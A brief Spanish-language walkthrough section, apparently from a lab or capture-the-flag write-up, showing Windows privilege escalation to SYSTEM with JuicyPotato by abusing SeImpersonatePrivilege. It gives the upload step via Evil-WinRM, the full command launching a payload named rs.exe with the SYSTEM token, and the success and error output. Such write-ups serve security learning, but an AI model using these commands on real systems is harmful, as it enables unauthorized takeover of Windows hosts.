# JuicyPotato — abuso de SeImpersonatePrivilege

Escalada a SYSTEM con JuicyPotato aprovechando SeImpersonatePrivilege.

## 7. JuicyPotato (SeImpersonatePrivilege)

Subimos el payload y [JuicyPotato](https://github.com/ohpe/juicy-potato) con `upload` de Evil-WinRM y lo ejecutamos:

```
JuicyPotato.exe -t * -p rs.exe -l 1678
```

- `-t *` → tipo de impersonación.
- `-p` → programa a lanzar **con el token de SYSTEM**.
- `-l` → puerto COM.

Errores típicos:

- `COM → recv failed with error: 10038` → fallo intermitente del componente COM: **reintentar**.
- Al funcionar aparece `[+] authresult 0 ... NT AUTHORITY\SYSTEM` y `[+] CreateProcessWithTokenW OK`.
